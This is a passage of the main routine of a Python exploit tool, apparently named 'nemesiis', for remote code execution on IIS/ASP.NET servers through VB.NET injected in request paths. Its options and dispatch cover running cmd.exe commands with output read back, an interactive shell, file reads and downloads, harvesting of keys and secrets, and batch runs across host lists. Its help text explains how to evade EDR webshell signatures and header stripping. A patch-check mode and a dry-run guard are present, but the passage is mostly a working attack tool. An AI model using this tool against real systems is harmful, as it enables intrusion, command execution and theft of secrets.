                             "banner is absent or stripped ('8.0' or 'IIS/8.0'); overrides the "
                             "banner for the corpus-coverage mapping. With --coverage: print "
                             "that one generation's coverage row. The OS is NEVER guessed from "
                             "a System.Web.dll / X-AspNet-Version value -- those follow the "
                             ".NET branch, not the Windows build; an unmapped token reports "
                             "coverage=unknown")
    parser.add_argument("--tag", metavar="NONCE",
                        help="echo NEMESIIS-RCE:<NONCE> from the request path in the response body "
                             "(cross-tool correlation); 1-40 chars of [0-9A-Za-z._-]")
    parser.add_argument("--exec", dest="exec_cmd", metavar="CMD",
                        help="two-request stable execution: request 1 spawns "
                             "`cmd.exe /c CMD > <--exec-out> 2>&1` via Diagnostics.Process.Start "
                             "(exe/args in the X, Y headers), request 2 reads --exec-out back in-band")
    parser.add_argument("--exec-out", default="C:\\Windows\\Temp\\nrs_out.txt",
                        help="--exec: temp file the command output is redirected to "
                             "(default C:\\Windows\\Temp\\nrs_out.txt)")
    parser.add_argument("--exec-sleep", type=float, default=1.5,
                        help="--exec: seconds to wait between the spawn and the read-back (default 1.5)")
    parser.add_argument("--exec-split", dest="exec_split_cmd", metavar="CMD",
                        help="hardened --exec: the command writes stdout and stderr to TWO files "
                             "(<--exec-split-out>o.txt / e.txt) which are both read back, instead of "
                             "a single `> f 2>&1`. Rationale (CN intel): `2>&1` is an EDR webshell "
                             "signature. Same two-request machinery as --exec")
    parser.add_argument("--exec-split-out", default="C:\\Windows\\Temp\\nrs_",
                        help="--exec-split: path prefix for the two output files "
                             "(default C:\\Windows\\Temp\\nrs_ -> nrs_o.txt / nrs_e.txt)")
    parser.add_argument("--query-cmd", action="store_true",
                        help="carry the --cmd / --exec / --exec-split command in the query string "
                             "(?q=...) instead of the X/Y headers; the injected VB reads "
                             "Request(\"q\"). The query has no http.sys length limit and survives "
                             "header stripping (CN intel)")
    parser.add_argument("--sidestep", "--maxlen-bypass", dest="sidestep", action="store_true",
                        help="with --exec / --exec-split: run the command in a SINGLE request "
                             "(no two-request spawn+read-back) by injecting a compact "
                             "Shell(...,Wait=True) body that writes %%TEMP%%\\o and reflects it in "
                             "the same response. The Searchlight maxUrlLength sidestep does NOT "
                             "lift the http.sys segment cap; this instead keeps "
                             "the payload under that cap. Command is embedded in the path")
    parser.add_argument("--patch-check", action="store_true",
                        help="read the on-disk System.Web.dll FileVersion (via the exec path) and "
                             "decide PATCHED/UNPATCHED/UNKNOWN against the Dec-2026 .NET Framework fix "
                             "(KISA/KrCERT matrix: 3.5 2.0.50727.8990, 4.7.x 4.7.4152.0, 4.8 4.8.4813.0, "
                             "4.8.1 4.8.9366.0, 4.8.10011.x 4.8.10011.0 on Win11 26H2/KB5137299). "
                             "--json for JSON; UNKNOWN where exec is sandboxed or "
                             "the branch is unlisted. Standalone mode")
    parser.add_argument("--patch-out", default=PATCH_OUT_DEFAULT,
                        help="--patch-check: temp file the version output is redirected to "
                             "(default C:\\Windows\\Temp\\nrs_ver.txt)")
    parser.add_argument("--patch-names", type=int, default=6,
                        help="--patch-check: cap the number of WinSxS names tried, so a "
                             "process-sandboxed host (exec cannot run) is not hammered (default 6)")
    parser.add_argument("--fleet", metavar="HOSTS_FILE",
                        help="paced, resumable batch marker check across a host list; writes a TSV "
                             "(--out) and prints HIT lines")
    parser.add_argument("--workers", type=int, default=4,
                        help="--fleet: concurrent workers (default 4)")
    parser.add_argument("--coverage", action="store_true",
                        help="OFFLINE standalone mode: print the carrier corpus coverage -- the "
                             "netfx4-/netfx- families with the versions held, and every mapped "
                             "IIS generation with its required netfx- 2.0/3.5 carrier as "
                             "HELD/MISSING. Contacts nothing (no --target needed). Exit 1 when "
                             "any generation is MISSING, 0 when all are held. Combine with "
                             "--iis-version TOKEN to also print that generation's row")
    parser.add_argument("--json", action="store_true",
                        help="machine-readable JSON for --check / --patch-check / --disclose")
    parser.add_argument("--version", action="version",
                        version="nemesiis %s" % _PKG_VERSION,
                        help="print the version and exit")

    args = parser.parse_args()

    # --dry-run is enforced at the send() chokepoint, not per mode. Set the flag
    # for every code path before any dispatch happens.
    global DRY_RUN
    DRY_RUN = bool(getattr(args, "dry_run", False))

    # --winsxs-file: swap the corpus for one the operator supplied. Rebinding the
    # module globals is what target_names() and the ordering helpers read.
    if getattr(args, "user_agent", None):
        global USER_AGENT
        USER_AGENT = args.user_agent

    if getattr(args, "proxy", None):
        global PROXY
        if ":" not in args.proxy:
            parser.error("--proxy expects HOST:PORT")
        ph, _, pp = args.proxy.rpartition(":")
        try:
            PROXY = (ph, int(pp))
        except ValueError:
            parser.error("--proxy port must be numeric")

    if getattr(args, "winsxs_file", None):
        global WINSXS_DIRS, PROVENANCE
        try:
            WINSXS_DIRS, PROVENANCE, _ = load_carriers(args.winsxs_file)
        except (OSError, ValueError) as error:
            parser.error("--winsxs-file: %s" % error)
        print("note: corpus overridden from %s (%d carriers)"
              % (args.winsxs_file, len(WINSXS_DIRS)))

    if getattr(args, "smart", False) and not args.fleet:
        parser.error("--smart applies to --fleet runs only (it fingerprints each host "
                     "before deciding whether a carrier is worth trying); use "
                     "--fingerprint for a single host")
    if args.triage and args.exhaustive:
        parser.error("--triage and --exhaustive are alternative depth stages "
                     "(--triage = depth 8 only, --exhaustive = --dots 8,12,16)")
    if (args.triage or args.exhaustive) and args.dots is not None:
        parser.error("--triage/--exhaustive set the depth stage; drop --dots "
                     "(escalate from --triage by re-running with --exhaustive or --dots)")

    try:
        args.dots = parse_dots_values(args.dots)
    except ValueError as error:
        parser.error(str(error))

    if args.profile:
        global PROFILES_PATH
        PROFILES_PATH = os.path.abspath(os.path.expanduser(args.profile))
    stats_reset()

    if args.callback and not args.cmd:
        parser.error("--callback requires --cmd")
    if args.header_cmd and not args.cmd:
        parser.error("--header-cmd requires --cmd")
    if args.proc and not args.cmd:
        parser.error("--proc requires --cmd")
    if args.header_cmd and args.proc:
        parser.error("--header-cmd and --proc are mutually exclusive")
    if args.query_cmd and not (args.cmd or args.exec_cmd or args.exec_split_cmd
                               or args.patch_check):
        parser.error("--query-cmd requires --cmd, --exec, --exec-split or --patch-check")
    if args.query_cmd and (args.header_cmd or args.proc or args.compact or args.simple
                           or args.callback):
        parser.error("--query-cmd cannot be combined with --header-cmd/--proc/--compact/"
                     "--simple/--callback")
    if args.sidestep and not (args.exec_cmd or args.exec_split_cmd):
        parser.error("--sidestep requires --exec or --exec-split")
    if args.sidestep and args.query_cmd:
        parser.error("--sidestep embeds the command in the request path; it is not "
                     "compatible with --query-cmd (use one or the other)")
    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")

    # --iis-version: an operator-stated generation (banner absent), or a
    # single-row detail request for --coverage. Normalized to 'IIS/<token>' so
    # iis_from_server() extracts it; an unmapped token is allowed and reports
    # coverage=unknown at run time (never guessed, never refused silently).
    if args.iis_version is not None:
        token = iis_from_server(args.iis_version)
        if not token:
            if re.fullmatch(r"[0-9]+(?:\.[0-9]+)?", args.iis_version.strip()):
                token = args.iis_version.strip()
            else:
                parser.error("--iis-version must look like '8.0' or 'IIS/8.0' "
                             "(got %r)" % args.iis_version)
        args.iis_version = "IIS/" + token
        if not (args.check or args.coverage):
            parser.error("--iis-version applies to --check (it overrides the "
                         "Server-banner coverage mapping when the banner is absent) "
                         "or to --coverage (single-row detail)")

    apply_encodings(args.breakout_enc, args.traversal_enc, args.backslash_enc)

    # --query-cmd carries the command in the query and delivers output via the
    # two-request read-back (the CN 13337356453 pattern): a bare `--cmd` under
    # --query-cmd is routed through the --exec machinery.
    if args.query_cmd and args.cmd and not (args.exec_cmd or args.exec_split_cmd):
        args.exec_cmd, args.cmd = args.cmd, None

    if args.tag is not None and not re.fullmatch(r"[0-9A-Za-z._-]{1,40}", args.tag):
        parser.error("--tag must be 1-40 chars of [0-9A-Za-z._-]")

    # --webroot-preset: a known app webroot implies the auto pad; it is
    # the operator-friendly spelling of --pad-auto --webroot-len N.
    if args.webroot_preset:
        if args.webroot_len is not None:
            parser.error("--webroot-preset implies --webroot-len %d (%s); drop the "
                         "explicit --webroot-len"
                         % (WEBROOT_PRESETS[args.webroot_preset][0], args.webroot_preset))
        if args.pad is not None:
            parser.error("--webroot-preset implies --pad-auto; it is mutually exclusive "
                         "with an explicit --pad")
        args.webroot_len = WEBROOT_PRESETS[args.webroot_preset][0]

    # delivery-knob validation (pad scaling + multi-segment split).
    if args.webroot_len is not None:
        if args.webroot_len < 0:
            parser.error("--webroot-len must be >= 0")
        args.pad_auto = True # --webroot-len implies the auto pad
    if args.pad_auto and args.webroot_len is None:
        parser.error("--pad-auto needs --webroot-len N (the physical webroot length, e.g. "
                     "18 for C:\\inetpub\\wwwroot, ~74 for Exchange /owa/auth)")
    if args.pad_auto and args.pad is not None:
        parser.error("--pad-auto/--webroot-len and an explicit --pad are mutually exclusive")
    if args.pad is not None and args.pad < 0:
        parser.error("--pad must be >= 0 (0 omits the s-pad segment)")
    if args.pad_auto and args.simple:
        parser.error("--pad-auto scales the universal chain's s-pad; --simple pads itself "
                     "(its A-shim is computed from the injection length)")
    if args.split_chars is not None and not 16 <= args.split_chars <= 2000:
        parser.error("--split-chars must be within 16..2000")
    if (args.split or args.split_chars is not None) and args.simple:
        parser.error("--split applies to the universal chain (the --simple known-page form "
                     "has no multi-segment variant)")

    # --page-lang guard: the Gadget-C "existing page" precondition.
    if args.page_lang == "c#":
        parser.error("--page-lang c#: a C#-declared page (e.g. OWA logon.aspx) is NOT a "
                     "valid Gadget-C target -- the injected U+2028/U+201C statements are "
                     "VB.NET and never run under the C# provider (VulnCheck/iceberg-deep "
                     "precondition); find a VB or language-less page or use the universal "
                     "WinSxS chain")
    if args.page_lang != "vb" and not args.simple:
        parser.error("--page-lang applies to --simple --page (the Gadget-C existing-page "
                     "variant)")

    # Standalone batch / verdict / two-request modes, each exits on its own.
    if args.coverage:
        # offline corpus-coverage report -- contacts nothing, so it must
        # not be combinable with anything that would (or that needs --target).
        if (args.target or args.fleet or args.check or args.cmd or args.callback
                or args.read or args.native or args.download or args.disclose
                or args.simple or args.target_rel or args.exec_cmd or args.exec_split_cmd
                or args.patch_check or args.sidestep
                or args.harvest in ("keys", "autogen", "secrets", "all")):
            parser.error("--coverage is a standalone offline mode: it contacts "
                         "nothing (combine it with nothing but --iis-version)")
        sys.exit(run_coverage(args))
    if args.shell:
        if (args.check or args.cmd or args.callback or args.read or args.native
                or args.download or args.disclose or args.simple or args.patch_check
                or args.exec_cmd or args.exec_split_cmd or args.contrib_carriers
                or args.harvest in ("keys", "autogen", "secrets", "all")):
            if args.exec_split_cmd:      # allow a first command to be pre-seeded
                pass
            else:
                parser.error("--shell is a standalone interactive mode "
                             "(only --winsxs/--delay/--exec-sleep/--timeout apply)")
        sys.exit(run_shell(args))
    if args.selftest:
        if (args.target or args.fleet or args.check or args.cmd or args.callback or args.read
                or args.native or args.download or args.disclose or args.simple
                or args.target_rel or args.exec_cmd or args.exec_split_cmd or args.patch_check
                or args.sidestep or args.contrib_carriers
                or args.harvest in ("keys", "autogen", "secrets", "all")):
            parser.error("--selftest is an offline mode: it contacts nothing "
                         "(combine it with nothing)")
        sys.exit(run_selftest(args))
    # The default marker collides with an ACTIVE campaign's IOC (see README
    # "Marker collision"). Warn once per live run, so nobody leaves
    # campaign-identical artifacts on a client host by default.
    if not args.dry_run and not getattr(args, "tag", None) and not args.fingerprint:
        print("note: default marker NEMESIIS-RCE:<hostname> is the SAME shape an active "
              "campaign writes (two vendors + a victim artifact). On client hosts, set "
              "--tag <something-unique> so your probes cannot be mistaken for an "
              "intrusion - or for someone else's.", file=sys.stderr)
    if args.fingerprint:
        sys.exit(run_fingerprint(args))
    if args.fleet:
        if (args.cmd or args.exec_cmd or args.exec_split_cmd or args.patch_check or args.read
                or args.simple or args.native or args.download or args.disclose or args.sidestep
                or args.harvest in ("keys", "autogen", "secrets", "all")):
            parser.error("--fleet is a standalone mode (only --out/--workers/--delay/--check/--tag apply)")
        sys.exit(run_fleet(args))
    if not args.target:
        parser.error("--target is required (or use --fleet)")
    if args.patch_check:
        if (args.cmd or args.check or args.read or args.native or args.download or args.simple
                or args.exec_cmd or args.exec_split_cmd):
            parser.error("--patch-check is a standalone mode")
        sys.exit(run_patch_check(args))
    if args.contrib_carriers:
        if (args.cmd or args.check or args.read or args.native or args.download or args.simple
                or args.exec_cmd or args.exec_split_cmd or args.patch_check or args.disclose
                or args.sidestep or args.harvest in ("keys", "autogen", "secrets", "all")):
            parser.error("--contrib-carriers is a standalone mode "
                         "(only --winsxs/--harvest-names/--harvest-out/--delay apply)")
        sys.exit(run_contrib_carriers(args))
    if args.harvest in ("keys", "autogen", "secrets", "all"):
        if (args.cmd or args.check or args.read or args.native or args.download or args.simple
                or args.exec_cmd or args.exec_split_cmd or args.patch_check or args.disclose
                or args.sidestep):
            parser.error("--harvest keys/secrets/all is a standalone impact mode "
                         "(read-only demonstration; no cmd/exec/read/native/download)")
        sys.exit(run_harvest_impact(args))
    if args.disclose:
        if (args.cmd or args.check or args.read or args.native or args.download or args.simple
                or args.exec_cmd or args.exec_split_cmd or args.patch_check):
            parser.error("--disclose is a standalone mode (read-only GET; no cmd/exec/read)")
        sys.exit(run_disclose(args))
    if args.exec_split_cmd:
        if args.cmd or args.check or args.read or args.native or args.download or args.simple \
                or args.exec_cmd:
            parser.error("--exec-split is a standalone mode")
        sys.exit(run_exec_sidestep(args, split=True) if args.sidestep else run_exec_split(args))
    if args.exec_cmd:
        if args.cmd or args.check or args.read or args.native or args.download or args.simple:
            parser.error("--exec is a standalone mode")
        sys.exit(run_exec_sidestep(args) if args.sidestep else run_exec(args))
    if args.check:
        if args.cmd or args.read or args.native or args.download:
            parser.error("--check sends the marker only; do not combine it with exec/read/native/download")
        sys.exit(run_check(args))

    def make_body(nonce):
        if args.read:
            return build_body_read(nonce)
        if args.native:
            return build_body_native(nonce, args.native, args.path)
        if args.simple:
            return build_body_simple(nonce, cmd=args.cmd, header_cmd=use_header, proc=args.proc)
        return build_body(nonce, cmd=args.cmd, callback=args.callback,
                          compact=args.compact, header_cmd=use_header, proc=args.proc,
                          tag=args.tag)

    # Auto-fit: the default --cmd payload is long. If it would overflow the http.sys
    # segment budget the request is rejected with a bare 400 before ASP.NET sees it,
    # so silently switch to the X-header path (short body, command in a header).
    # --split opts out: it is the explicit operator choice to ride the path in
    # multiple segments instead (q99266 form).
    use_header = args.header_cmd
    split = bool(args.split or args.split_chars is not None)
    if args.cmd and not (args.proc or args.header_cmd or args.compact or args.simple
                         or split):
        if seg_len_body(make_body("deadbeef")) > SEG_BUDGET:
            use_header = True
            print("note: --cmd payload over the %d-char segment budget; using the X header path"
                  % SEG_BUDGET)

    extra = []
    if use_header:
        extra.append("X: " + args.cmd)
    if args.proc:
        exe, _, rest = args.cmd.partition(" ")
        extra += ["X: " + exe, "Y: " + rest]
    if args.read:
        extra.append("F: " + args.read)
    if args.native in ("dir", "dirs"):
        extra.append("F: " + (args.path or "."))
    if args.decode:
        import urllib.parse as up
        print("--- injected VB.NET (U+2028 -> newline) ---")
        print("\n".join(up.unquote(s) for s in make_body(args.nonce or "deadbeef")))

    vulnerable = False
    found_name = None
    names = target_names(args)

    if args.download:
        tries = max(1, args.attempts) + 3 # ride out load-balancer 404/5xx flips
        for name in names:
            for _ in range(tries):
                data, status = download_once(args.target, name, args.download, args.timeout,
                                             args.insecure, args.retries, args.backoff,
                                             args.connect_timeout)
                if data is not None:
                    out = args.out or os.path.basename(args.download.replace("\\", "/"))
                    with open(out, "wb") as fh:
                        fh.write(data)
                    print("downloaded %d bytes -> %s" % (len(data), out))
                    if not args.no_cache:
                        save_profile(args.target, scheme=urlsplit(args.target).scheme, winsxs=name)
                    sys.exit(1)
                if args.delay:
                    time.sleep(args.delay)
            print("name %s: no data (%s)" % (name, status))
        sys.exit(0)

    mode = "cmd" if args.cmd else "marker"
    if args.read:
        mode = "read"
    elif args.native:
        mode = "native:" + args.native
    attempts = 1 if (args.dry_run or args.nonce) else max(1, args.attempts)
    pad, split, seg_max = universal_kwargs(args) # delivery knobs
    if split and not args.dry_run:
        body_probe = make_body("deadbeef")
        segs = split_body_segments(body_probe, seg_max)
        if len(segs) > 1:
            print("note: --split packs the injected VB into %d path segments of "
                  "<=%d decoded chars (q99266/cssxn multi-segment form)"
                  % (len(segs), seg_max))
        over = [i for i, el in enumerate(body_probe) if len(unquote(el)) > seg_max]
        if over:
            print("note: statement(s) %s exceed the %d-char per-segment budget and were "
                  "hard-cut; VB may reject a mid-statement cut (prefer the X-header path "
                  "for a long --cmd)" % (over, seg_max))
    for name in names:
        if args.dry_run:
            nonce = args.nonce or uuid.uuid4().hex[:8]
            uniq = "".join(random.choices(string.ascii_letters, k=args.uniq_len))
            path = path_simple(args.page, make_body(nonce), pad=args.pad) if args.simple \
                else path_universal(name, make_body(nonce), uniq, target_rel=args.target_rel,
                                    base_path=args.base_path, dots=first_dots(args),
                                    pad=pad, split=split, seg_max=seg_max)
            print("GET " + path)
            _, _, _, request = build_request(args.target, path, extra, args.host_header)
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        for i in range(attempts):
            nonce = args.nonce or uuid.uuid4().hex[:8]
            uniq = "".join(random.choices(string.ascii_letters, k=args.uniq_len))
            path = path_simple(args.page, make_body(nonce), pad=args.pad) if args.simple \
                else path_universal(name, make_body(nonce), uniq, target_rel=args.target_rel,
                                    base_path=args.base_path, dots=first_dots(args),
                                    pad=pad, split=split, seg_max=seg_max)
            host, port, tls, request = build_request(args.target, path, extra, args.host_header)
            tag = (" try=%d/%d" % (i + 1, attempts)) if attempts > 1 else ""
            print("target=" + args.target + " winsxs=" + str(name) + " nonce=" + nonce
                  + " mode=" + mode + tag)
            vulnerable, status, head, body = attempt(
                host, port, tls, request, args.timeout, args.insecure,
                args.verbose, args.retries, args.backoff, args.connect_timeout)
            _stat_inc("carriers_tried")
            report(status, head, body, args.verbose)
            if args.native == "tcp" and body is not None:
                reachable = b"T:O" in body
                if reachable:
                    vulnerable = True
                print("probe %s: %s" % (args.path, "REACHABLE" if reachable
                                        else "no marker (closed/filtered)"))
            if vulnerable or not is_soft_fail(status):
                break # hit, or a hard miss -> next name
            if args.delay:
                time.sleep(args.delay)
        if not vulnerable and not args.no_cache and name and status and miss_status(status):
            # negative cache: remember this carrier's hard 4xx miss at the
            # depth this loop runs (soft fails / 200-no-marker are never cached).
            record_miss(args.target, name, status, [first_dots(args)], args.host_header)
        if vulnerable:
            found_name = name
            if not args.no_cache:
                fields = {"scheme": urlsplit(args.target).scheme, "winsxs": name, "mode": mode}
                if args.harvest == "winsxs" and not args.simple:
                    got = harvest(args.target, name, args.timeout, args.insecure, args.retries)
                    if got:
                        fields["names"] = got
                        fields["winsxs"] = prefer_names(got, name)
                        print("harvested %d names; cached best=%s" % (len(got), fields["winsxs"]))
                save_profile(args.target, **fields)
            break
        if args.delay:
            time.sleep(args.delay)
    if args.stats and not args.dry_run:
        print_stats(args, found_name)
    sys.exit(1 if vulnerable else 0)


if __name__ == "__main__":
    try:
        main()
    except DryRunBlocked as blocked:
        print("DRY-RUN: %s -- no socket was opened" % blocked)
        print("DRY-RUN: would have sent %d bytes" % len(blocked.request))
